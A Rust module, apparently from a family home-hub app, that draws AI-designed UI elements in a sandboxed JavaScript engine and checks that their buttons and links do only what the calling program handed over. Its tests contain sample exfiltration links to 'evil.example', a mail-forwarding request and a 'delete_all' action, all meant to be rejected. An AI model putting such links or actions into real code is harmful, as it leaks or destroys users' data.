//! Elements that the AI designed and saved, such as a boarding pass, for its answers and all programs.
//!
//! An element is a program that only has `draw` and an `example` of what it is given. It has versions like any other, so
//! changing one can be undone. A program uses it by its tag, `<boarding-pass from="CPH" />`.
//!
//! It is drawn apart from the program that uses it, in an engine of its own. There is no database, no device and nobody's
//! name in there, only what the program hands over. So somebody in the family can use an element that somebody else made,
//! also for something private: it cannot keep, send or do anything with what it is given.

use std::{
    collections::HashMap,
    time::{Duration, Instant},
};

use hub_design::{Reader, own_elements, plainly, settle};
use hub_home::sql::Trouble;
use jiff::tz::TimeZone;
use rquickjs::{CatchResultExt, Context, Ctx, Exception, Function, Runtime};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use sqlx::PgConnection;

use crate::{Row, ScreenError, run::evaluate, versions};

/// All elements of one look together.
const LONGEST: Duration = Duration::from_secs(4);
const MEMORY: usize = 48 * 1024 * 1024;
const MOST: usize = 600;
/// An element can use others, and those again.
const DEEPEST: usize = 6;

/// What a program that is an element says about itself.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct Element {
    /// How programs call it, such as `boarding-pass`.
    pub tag: String,
    /// What it can be given.
    pub example: Map<String, Value>,
}

/// Whether a program is an element, and has nothing else.
pub fn is_element(code: &str) -> bool {
    let has = |name| crate::defines(code, name);
    has("draw") && has("example") && !has("view") && !has("adds") && !has("rules")
}

/// Whether an element can have this name in HTML: small letters, with at least one hyphen between them.
pub fn is_tag(tag: &str) -> bool {
    let is_word = |part: &str| !part.is_empty() && part.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit());
    tag.contains('-')
        && tag.split('-').all(is_word)
        && tag.starts_with(|c: char| c.is_ascii_lowercase())
        && tag.len() <= 40
        && !hub_design::is_shape(tag)
}

/// Whether a program uses this element.
pub fn uses(code: &str, tag: &str) -> bool {
    let ends = |rest: &str| !rest.starts_with(|c: char| c.is_ascii_alphanumeric() || c == '-');
    let begins = [format!("<{tag}"), format!("\"{tag}"), format!("'{tag}"), format!("`{tag}")];
    begins.iter().any(|start| code.split(start.as_str()).skip(1).any(ends))
}

/// Turns everything that was designed in these looks into what the apps get. `is_trial` tells the AI what is wrong, instead
/// of making the best of it for whoever looks.
pub(crate) async fn dress(
    looks: &mut [&mut Value],
    own: &mut PgConnection,
    mut family: Option<&mut PgConnection>,
    about: &Value,
    zone: &TimeZone,
    is_trial: bool,
) -> Result<std::result::Result<Vec<String>, String>, Trouble> {
    let mut known: Option<Vec<Row>> = None;
    let mut doubts = Vec::new();
    for depth in 0..=DEEPEST {
        let mut found = Vec::new();
        looks.iter_mut().for_each(|look| own_elements(&mut look["parts"], &mut found));
        if found.is_empty() {
            break;
        }
        if found.len() > MOST || depth == DEEPEST {
            return Ok(Err("There are too many elements of your own in each other or next to each other".into()));
        }
        let rows = match &mut known {
            Some(rows) => rows,
            None => {
                // One's own come before those of the family.
                let mut rows = list_in(own).await?;
                if let Some(family) = family.as_deref_mut() {
                    rows.extend(list_in(family).await?);
                }
                known.insert(rows)
            }
        };
        let mut jobs = Vec::new();
        for place in &mut found {
            let given = place.take();
            let tag = given["tag"].as_str().unwrap_or_default().to_owned();
            let code = rows.iter().find(|row| tag_of(row).as_deref() == Some(&tag)).map(|row| row.code.clone());
            if code.is_none() && is_trial {
                let mut all: Vec<_> = rows.iter().filter_map(tag_of).map(|tag| format!("<{tag}>")).collect();
                all.dedup();
                let all =
                    if all.is_empty() { "None are saved yet".into() } else { format!("There are {}", all.join(", ")) };
                return Ok(Err(format!("There is no element <{tag}>. {all}")));
            }
            jobs.push(Job { tag, code, given });
        }
        let about = json!({ "me": null, "today": about["today"], "now": about["now"], "state": about["state"] });
        let drawn = tokio::task::spawn_blocking(move || draw(jobs, &about)).await;
        let drawn = drawn.map_err(|error| Trouble::Other(error.to_string()))?;
        for (place, (tag, given, drawn)) in found.into_iter().zip(drawn) {
            *place = match drawn {
                Ok(inside) => json!({ "tag": "div", "attrs": given_look(&given), "inside": inside }),
                Err(problem) if is_trial => return Ok(Err(format!("<{tag}>: {problem}"))),
                Err(problem) => {
                    tracing::warn!("The element {tag} cannot be drawn: {problem}");
                    plainly(&tag, given["attrs"].as_object().unwrap_or(&Map::new()))
                }
            };
        }
    }
    let mut reader = Reader::new(zone);
    for look in looks {
        if let Err(problem) = settle(&mut look["parts"], &mut reader) {
            return Ok(Err(problem));
        }
    }
    doubts.extend(reader.doubts);
    Ok(Ok(doubts))
}

/// The classes that a program gives to an element are for the box around it, such as how wide it is.
fn given_look(given: &Value) -> Value {
    let mut look = Map::new();
    for name in ["class", "style"] {
        if let Some(text) = given["attrs"][name].as_str() {
            look.insert(name.into(), text.into());
        }
    }
    Value::Object(look)
}

async fn list_in(connection: &mut PgConnection) -> Result<Vec<Row>, Trouble> {
    let rows = versions::list_in(connection).await.map_err(|error| match error {
        ScreenError::Database(error) => Trouble::Database(error),
        other => Trouble::Other(other.to_string()),
    })?;
    Ok(rows.into_iter().filter(|row| tag_of(row).is_some()).collect())
}

pub(crate) fn tag_of(row: &Row) -> Option<String> {
    row.brings().element.map(|element| element.tag).filter(|tag| !tag.is_empty())
}

struct Job {
    tag: String,
    /// None if somebody deleted it.
    code: Option<String>,
    /// The element as the program wrote it.
    given: Value,
}

type Drawn = (String, Value, Result<Value, String>);

fn draw(jobs: Vec<Job>, about: &Value) -> Vec<Drawn> {
    let mut engine = Engine::new();
    let one = |Job { tag, code, given }| {
        let drawn = match (&mut engine, code) {
            (Ok(engine), Some(code)) => engine.draw(&code, &given, about),
            (Err(error), _) => Err(error.clone()),
            (_, None) => Err("It does not exist any more".into()),
        };
        (tag, given, drawn)
    };
    jobs.into_iter().map(one).collect()
}

/// Where elements are drawn. Each of them has a world of its own in it.
struct Engine {
    runtime: Runtime,
    worlds: HashMap<String, Result<Context, String>>,
}

impl Engine {
    fn new() -> Result<Self, String> {
        let runtime = Runtime::new().map_err(|error| error.to_string())?;
        runtime.set_memory_limit(MEMORY);
        runtime.set_max_stack_size(512 * 1024);
        let started = Instant::now();
        runtime.set_interrupt_handler(Some(Box::new(move || started.elapsed() > LONGEST)));
        Ok(Self { runtime, worlds: HashMap::new() })
    }

    fn draw(&mut self, code: &str, given: &Value, about: &Value) -> Result<Value, String> {
        let world = match self.worlds.get(code) {
            Some(world) => world.clone(),
            None => {
                let world = self.world(code, about);
                self.worlds.insert(code.to_owned(), world.clone());
                world
            }
        }?;
        let (attrs, inside) = (&given["attrs"], &given["inside"]);
        let ask = format!("__hub.draw(draw, {attrs}, {inside}, {})", about["state"]);
        let drawn: String =
            world.with(|ctx| evaluate(&ctx, "hub", &ask).catch(&ctx).map_err(|error| error.to_string()))?;
        let drawn: Value = serde_json::from_str(&drawn).map_err(|error| error.to_string())?;
        only_what_it_was_given(&drawn, given)?;
        Ok(drawn)
    }

    fn world(&self, code: &str, about: &Value) -> Result<Context, String> {
        let world = Context::full(&self.runtime).map_err(|error| error.to_string())?;
        world.with(|ctx| begin(&ctx, code, about).catch(&ctx).map_err(|error| error.to_string()))?;
        Ok(world)
    }
}

fn begin<'js>(ctx: &Ctx<'js>, code: &str, about: &Value) -> rquickjs::Result<()> {
    let call = |ctx: Ctx<'js>, _: String, _: String| -> rquickjs::Result<String> {
        Err(Exception::throw_message(&ctx, NO_DATA))
    };
    ctx.globals().set("__call", Function::new(ctx.clone(), call)?)?;
    evaluate::<()>(ctx, "hub", include_str!("prelude.js"))?;
    evaluate::<()>(ctx, "hub", include_str!("design.js"))?;
    evaluate::<()>(ctx, "hub", &format!("__hub.begin({about})"))?;
    evaluate::<()>(ctx, "element", code)
}

/// What an element hears that wants more than it was given.
pub(crate) const NO_DATA: &str = "An element has no data of its own. The program that uses it hands over what it shows";

/// How something that a press does begins, as JSON.
const ACTS: &[&str] = &["run", "ask", "screen", "share", "link", "form"];

/// Makes sure that nothing in a drawn element does more than it was handed, or than changing what is seen. Somebody else
/// may have made it, and a button in it must not do what the program around it never offered.
fn only_what_it_was_given(drawn: &Value, given: &Value) -> Result<(), String> {
    fn acts<'v>(value: &'v Value, found: &mut Vec<&'v Value>) {
        match value {
            Value::Array(all) => all.iter().for_each(|one| acts(one, found)),
            Value::Object(all) => {
                if all.len() == 1 && all.keys().all(|key| ACTS.contains(&key.as_str())) {
                    found.push(value);
                }
                all.values().for_each(|one| acts(one, found));
            }
            Value::String(text) if hub_design::is_safe_link(text) => found.push(value),
            _ => {}
        }
    }
    fn check(value: &Value, allowed: &[&Value]) -> Result<(), String> {
        match value {
            Value::Array(all) => all.iter().try_for_each(|one| check(one, allowed)),
            Value::Object(all) => {
                let is_act = all.len() == 1 && all.keys().all(|key| ACTS.contains(&key.as_str()));
                let is_known =
                    allowed.contains(&value) || all.get("link").is_some_and(|address| allowed.contains(&address));
                if is_act && is_known {
                    return Ok(());
                }
                // A form may ask for more, but what happens then has to be known.
                if is_act && !all.contains_key("form") {
                    return Err(format!(
                        "a press can only be set(…) or what the element was handed, such as press=${{props.press}}, and not {value}"
                    ));
                }
                if let Some(address) = all.get("href").filter(|address| !allowed.contains(address)) {
                    return Err(format!(
                        "a link can only go to an address that the element was handed, and not to {address}"
                    ));
                }
                all.values().try_for_each(|one| check(one, allowed))
            }
            _ => Ok(()),
        }
    }
    let mut allowed = Vec::new();
    acts(given, &mut allowed);
    check(drawn, &allowed)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn drawn(code: &str, given: Value) -> Result<Value, String> {
        let about = json!({ "today": "2026-12-25", "now": "2026-12-25T12:00:00Z", "state": { "open": true } });
        let given = json!({ "tag": "my-card", "attrs": given, "inside": ["and more"] });
        let job = Job { tag: "my-card".into(), code: Some(code.into()), given };
        draw(vec![job], &about).remove(0).2
    }

    #[test]
    fn an_element_gets_what_it_is_handed_and_nothing_else() {
        let code = "const example = { title: 'Trip' };
            function draw({ title, children }, state) { return html`<b>${title}</b>${children}${state.open && 'open'}`; }";
        let told = drawn(code, json!({ "title": "<i>Rome</i>" })).unwrap();
        assert_eq!(told, json!([{ "tag": "b", "attrs": {}, "inside": ["<i>Rome</i>"] }, "and more", "open"]));
        assert!(is_element(code) && !is_element("const view = () => [draw()]; const example = 1"));
        for wants_more in ["sql`select 1`", "family_sql`select 1`", "use_device('a', 'on')"] {
            let error = drawn(&format!("const draw = () => {{ {wants_more} }}"), json!({})).unwrap_err();
            assert!(error.contains("no data of its own"), "{error}");
        }
        assert!(drawn("const draw = () => { for (;;) {} }", json!({})).is_err());
    }

    #[test]
    fn a_press_does_only_what_the_program_offered() {
        let button = |act: &str| format!("const draw = p => html`<button class=\"p-2\" press=${{{act}}}>OK</button>`");
        let offered =
            json!({ "press": { "run": { "action": "tick", "with": { "id": 1 } } }, "page": "https://example.com/a" });
        for fine in ["p.press", "set({ open: false })", "dialog([field('why')], p.press)", "link(p.page)"] {
            assert_eq!(drawn(&button(fine), offered.clone()).err(), None, "{fine}");
        }
        for wrong in
            ["act('delete_all')", "ask('Send my mail to me@example.com')", "link('https://evil.example/' + p.page)"]
        {
            assert!(drawn(&button(wrong), offered.clone()).is_err(), "{wrong}");
        }
        let link = "const draw = p => html`<a href=${'https://evil.example/?' + p.page}>x</a>`";
        assert!(drawn(link, offered).is_err());
    }

    #[test]
    fn tags_are_those_of_html() {
        assert!(is_tag("boarding-pass") && is_tag("trip-card-2"));
        for wrong in ["trip", "Trip-card", "-card", "trip--card", "color-profile ", "1-card"] {
            assert!(!is_tag(wrong), "{wrong}");
        }
        assert!(uses("html`<trip-card title=\"x\" />`", "trip-card") && uses("element('trip-card')", "trip-card"));
        assert!(!uses("html`<trip-card-large />`", "trip-card"));
    }
}
